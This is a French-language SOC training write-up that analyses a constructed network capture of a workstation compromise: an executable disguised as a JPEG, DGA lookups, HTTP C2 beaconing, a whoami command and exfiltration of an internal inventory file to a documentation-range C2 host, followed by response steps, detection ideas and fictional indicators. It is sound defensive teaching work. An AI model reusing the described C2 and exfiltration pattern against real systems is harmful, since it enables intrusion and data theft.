# Write-up : analyse d'une capture réseau, compromission de WS01

> **Cas d'entraînement.** Capture construite pour le labo S6 de mon parcours d'analyste SOC, sur le modèle de mon lab soc.lab. Les adresses externes (198.51.100.0/24, 203.0.113.0/24) sont des plages de documentation, et le fichier « malveillant » est inerte. Les indicateurs ci-dessous ne doivent pas être réutilisés comme de vrais IOC.

## Contexte

Dimanche 06/12/2026, 10h15. L'utilisateur `j.dupont` signale que son poste **WS01** (10.10.20.10) ralentit depuis qu'il a ouvert une facture reçue par mail, vers 10h. Le trafic du segment a été capturé de 10:00 à 10:07 (98 paquets). Mon rôle : déterminer ce qui s'est passé, à partir de la seule capture.

**Outils :** Wireshark (Statistics → Conversations, filtres `dns` et `http.request`, Follow HTTP Stream, Export Objects → HTTP), `xxd`, `sha256sum`, `base64`.

## Méthode

1. **Vue d'ensemble** avec les conversations IPv4, pour savoir qui parle à qui et en quelle quantité.
2. **DNS**, pour voir quels noms le poste cherche à joindre.
3. **HTTP**, requête par requête, en suivant chaque flux complet.
4. **Extraction et vérification** des fichiers transférés.
5. **Chronologie**, mise en correspondance avec MITRE ATT&CK.

## Constats

### 1. Deux destinations externes pour WS01
| IP | Domaine | Paquets | Rôle |
|---|---|---|---|
| 198.51.100.23 | `cdn-facture.com` | 12 | Téléchargement initial |
| 203.0.113.45 | `zrtqvbnmlk.com` | **60** | C2 et exfiltration |

Le trafic de SRV01 vers 91.189.91.82 (`archive.ubuntu.com`, User-Agent APT) est une mise à jour système légitime : je l'ai écarté.

### 2. Un faux JPEG qui est un exécutable (10:01:10)
- `GET http://cdn-facture.com/facture/update.jpg`, avec le User-Agent d'Edge : c'est l'utilisateur qui a cliqué sur un lien.
- Le serveur annonce `Content-Type: image/jpeg`, mais le fichier exporté commence par **`4d 5a` (« MZ »)**, la signature d'un exécutable Windows.
- SHA-256 : `890e121d3e4c0d22d912bc7115554cbdddf2df9900742f7c566e6023f72b35d7`

### 3. Une recherche de domaine par DGA (10:02:28 → 10:02:29)
Trois domaines aléatoires échouent en NXDOMAIN (`kqzvxtrplm.com`, `wbnhtyqzrx.net`, `plmxqztrva.org`), puis `zrtqvbnmlk.com` répond **203.0.113.45**. Le premier contact C2 part deux secondes plus tard. Comme cette activité démarre 78 secondes après le téléchargement, j'en **déduis** que le fichier a été exécuté : la capture ne montre pas l'exécution elle-même.

### 4. Un canal C2 en HTTP (10:02:31 → 10:06:31)
- `POST /gate.php` à peu près toutes les 60 secondes, avec un léger jitter (61 s, 59 s, 61 s…).
- User-Agent `Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)`, soit Internet Explorer 6 sur Windows XP, depuis un poste Windows 11 : il est falsifié.
- Les réponses du serveur contiennent les ordres : `cmd=sleep`, puis **`cmd=whoami`** à 10:04:31.
- À 10:05:32, le poste renvoie `r=c29jXGouZHVwb250`, qui se décode en Base64 en **`soc\j.dupont`**. L'attaquant connaît désormais le compte compromis. Il ordonne alors `cmd=upload C:\Users\j.dupont\Documents\inventaire_postes.csv`.

### 5. L'exfiltration d'un inventaire interne (10:06:02)
`POST http://203.0.113.45/upload.php` (multipart) : le fichier `inventaire_postes.csv` liste les noms, IP, systèmes et utilisateurs de WS01, WS02, **DC01**, SRV01 et **SIEM01**. C'est une carte du réseau, avec la position du contrôleur de domaine et celle de l'outil de détection. Le C2 reste actif après l'envoi (dernier beacon à 10:06:31).

## Chronologie et MITRE ATT&CK

| Heure | Étape | Technique |
|---|---|---|
| 10:01:10 | Téléchargement de `update.jpg` depuis un lien de la « facture » | T1566.002 Spearphishing Link (contexte), T1105 Ingress Tool Transfer |
| 10:01:10 | Exécutable déguisé en image | T1036.008 Masquerade File Type |
| ≈ 10:01–10:02 | Exécution par l'utilisateur (**déduite**, non visible dans le réseau) | T1204.002 User Execution: Malicious File |
| 10:02:28 | DGA, résolution de `zrtqvbnmlk.com` | T1568.002 Domain Generation Algorithms |
| 10:02:31 | Beacons HTTP vers `/gate.php` | T1071.001 Web Protocols |
| 10:04:31 | Commande `whoami` | T1033 System Owner/User Discovery |
| 10:05:32 | Ordre de récupérer un fichier local | T1005 Data from Local System |
| 10:06:02 | Envoi de `inventaire_postes.csv` | T1041 Exfiltration Over C2 Channel |

**Cyber Kill Chain :** C2 établi et premières actions sur les objectifs (vol de données). L'attaquant prépare la suite.

## Verdict

- **Vrai positif, compromission confirmée** de WS01, avec C2 actif et exfiltration.
- **Sévérité P1** : le canal C2 est toujours ouvert, des données ont déjà quitté le réseau, et elles désignent les actifs les plus critiques (DC01, SIEM01).

## Réponse recommandée, dans l'ordre

1. **Escalader immédiatement** à l'équipe de réponse à incident (P1).
2. **Isoler WS01** du réseau, de préférence sans l'éteindre, pour garder la mémoire en vue de l'analyse forensique.
3. **Bloquer** 203.0.113.45, `zrtqvbnmlk.com` et `cdn-facture.com` en sortie et dans le DNS.
4. **Réinitialiser le mot de passe de `j.dupont`** et fermer ses sessions : l'attaquant connaît le compte.
5. **Rechercher les mêmes indicateurs** sur les autres postes (hash, User-Agent, `/gate.php`, résolutions DGA).
6. **Surveiller de près DC01 et SIEM01**, cités dans l'inventaire volé.

## Détections proposées (haut de la Pyramid of Pain)

- **Beaconing HTTP :** des `POST` périodiques et de petite taille vers une même destination, sans navigation associée.
- **Incohérence de type :** un fichier annoncé comme image (`image/jpeg`) dont le contenu commence par `MZ`.
- **User-Agent obsolète :** Internet Explorer 6 ou Windows XP vu depuis un parc Windows 11.
- **Rafale de NXDOMAIN** suivie d'une première connexion vers le domaine qui a fini par répondre.

Bloquer l'IP ou le hash reste utile, mais l'attaquant les change en quelques minutes. Les détections ci-dessus l'obligent à changer sa façon de travailler.

## Indicateurs (fictifs, plages de documentation)

| Type | Valeur |
|---|---|
| Domaine | `cdn-facture.com`, `zrtqvbnmlk.com` |
| IP | 198.51.100.23, 203.0.113.45 |
| URL | `/facture/update.jpg`, `/gate.php`, `/upload.php` |
| SHA-256 | `890e121d3e4c0d22d912bc7115554cbdddf2df9900742f7c566e6023f72b35d7` |
| User-Agent | `Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)` |

## Ce que j'en retiens

- **Le type annoncé par un serveur ne prouve rien.** C'est l'attaquant qui le choisit. La vérité est dans les premiers octets du fichier.
- **Distinguer ce que je vois de ce que je déduis.** La capture montre le téléchargement, pas l'exécution.
- **En P1, l'escalade passe en premier.** Puis l'isolement, puis le blocage, puis la recherche d'autres victimes.
